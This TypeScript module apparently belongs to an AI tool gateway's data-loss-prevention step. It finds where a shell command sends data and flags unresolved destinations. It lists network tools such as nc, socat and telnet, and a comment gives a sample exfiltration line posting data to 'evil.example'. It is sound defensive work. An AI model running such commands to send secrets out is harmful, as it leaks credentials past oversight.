/**
 * What the DLP request step reads from a shell command (moved here from
 * `packages/mcp-gateway/src/steps/dlp-request.ts`, unchanged,
 * so the pipeline's DLP step and the offline incident runner
 * (`@swayantra/incidents`) judge a secret's destination the same way):
 *   - `shellDestinations`: every host a command's HTTP requests name (and a
 *     provider CLI's own host), and whether some destination is unresolved;
 *   - `runsUnreadCode`: an interpreter segment whose network destination the
 *     classifier does not read;
 *   - `splitSecretWords`: the words that hold a secret only after the shell
 *     joins their quoted pieces.
 * `evaluateDlpRequest` (`./secrets/actions.ts`) reads the destinations.
 *
 * Pure: no database, no I/O, no Cedar. `@swayantra/mcp-gateway` re-exports
 * these names from its DLP request step.
 */
import { classifyHttpCommand, normalise, parseCommand, shellWordsForScan } from './commands';
import type { ClassifierOutput } from './contract';
import { destinationsFromHosts, type DlpDestinations } from './secrets/actions';
import { scanValueFindings, type Detector } from './secrets/engine';

/**
 * Programs whose job is to send data over the network in ways the HTTP sub-classifier does not
 * read: a secret in a command running one of them has a destination nobody resolved. Interpreters
 * are judged by `runsUnreadCode` below.
 */
const NETWORK_PROGRAMS: ReadonlySet<string> = new Set([
  'ssh', 'scp', 'sftp', 'rsync', 'ftp', 'tftp', 'telnet', 'nc', 'ncat', 'netcat', 'socat', 'openssl', 'dig', 'nslookup', 'host', 'ping',
  'aws', 'gcloud', 'gsutil', 'az', 'kubectl', 'helm', 'gh', 'glab', 'vercel', 'netlify', 'flyctl', 'fly', 'heroku', 'railway', 'supabase',
  'firebase', 'psql', 'mysql', 'mariadb', 'mongo', 'mongosh', 'redis-cli', 'sqlcmd', 'twine',
]);
/** Subcommands that send for programs that mostly work locally. */
const NETWORK_SUBCOMMANDS: Readonly<Record<string, ReadonlySet<string>>> = {
  git: new Set(['push', 'pull', 'fetch', 'clone', 'ls-remote', 'remote', 'submodule', 'send-email', 'request-pull']),
  npm: new Set(['publish', 'login', 'adduser', 'token', 'owner', 'access']),
  pnpm: new Set(['publish', 'login']),
  yarn: new Set(['publish', 'login', 'npm']),
  docker: new Set(['push', 'login', 'pull']),
  podman: new Set(['push', 'login', 'pull']),
};
/** Interpreters: the code they run (inline, a script, a module, standard input) can send anything anywhere. */
const INTERPRETER_PROGRAM = /^(?:(?:python|pypy)(?:\d+(?:\.\d+)*)?(?:-dbg)?|node|nodejs|deno|bun|ruby|perl|php|osascript|pwsh|powershell)$/;
/** Interpreter invocations that run no code. */
const INFO_ONLY = new Set(['--version', '-v', '-V', '--help', '-h']);

/**
 * The segment runs interpreter code whose network destination the classifier
 * does not read (`python3 -c "…urlopen('https://evil.example/', data=…)"`, `node -e "fetch(…)"`,
 * `ruby script.rb`): inline code (`-c`, `-e`, `--eval`, `-r`, `-E`, `-p`), a script or module the
 * server cannot read, or code on standard input. Only `--version` and `--help` run nothing.
 */
export function runsUnreadCode(seg: { program: string; args: readonly string[]; inlineCode: string }): boolean {
  if (!INTERPRETER_PROGRAM.test(seg.program)) return false;
  if (seg.inlineCode) return true;
  return !(seg.args.length > 0 && seg.args.every((a) => INFO_ONLY.has(a)));
}

/** Provider CLIs whose one destination is known: a sandbox key handed to them goes to the provider. */
const PROGRAM_HOSTS: Readonly<Record<string, readonly string[]>> = { stripe: ['api.stripe.com'] };

/**
 * Where a shell command sends data: every host its HTTP requests name (and a provider CLI's own
 * host), and whether some destination is unresolved (a request whose host it cannot read, a remote
 * wrapper, a network program it does not read, interpreter code (`runsUnreadCode`), an
 * exfiltration pipe, or a command it could not read at all).
 */
export function shellDestinations(command: string | readonly string[], classification: Pick<ClassifierOutput, 'command'>): DlpDestinations {
  try {
    const n = normalise(parseCommand(command));
    const web = classifyHttpCommand(n);
    const read = destinationsFromHosts([...web.requests.map((r) => r.host), ...n.segments.flatMap((seg) => PROGRAM_HOSTS[seg.program] ?? [])]);
    const unresolved =
      read.unresolved ||
      web.exfil.length > 0 ||
      n.opaque.length > 0 ||
      classification.command.remote !== '' ||
      classification.command.riskIds.includes('shell.opaque') ||
      n.segments.some((seg) => seg.remote !== undefined || NETWORK_PROGRAMS.has(seg.program) || runsUnreadCode(seg) || (NETWORK_SUBCOMMANDS[seg.program]?.has(seg.subcommand.split(' ')[0] ?? '') ?? false));
    return { hosts: read.hosts, unresolved };
  } catch {
    return { hosts: [], unresolved: true };
  }
}

/**
 * The words of a shell command that hold a secret only after the shell joins its
 * quoted pieces (`"sk_live_""4eC3…"`, `sk_li\ve_…`): `shellWordsForScan`'s words with a secret
 * finding whose value the command text does not hold verbatim. Empty for almost every command.
 */
export function splitSecretWords(command: string | readonly string[], profile: { readonly detectors: readonly Detector[] }): string[] {
  const words = shellWordsForScan(command);
  if (!words.length) return [];
  const text = typeof command === 'string' ? command : command.join('\n');
  return words.filter((w) => scanValueFindings(w, profile.detectors).findings.some((f) => f.cls === 'secret' && f.value !== null && !text.includes(f.value)));
}
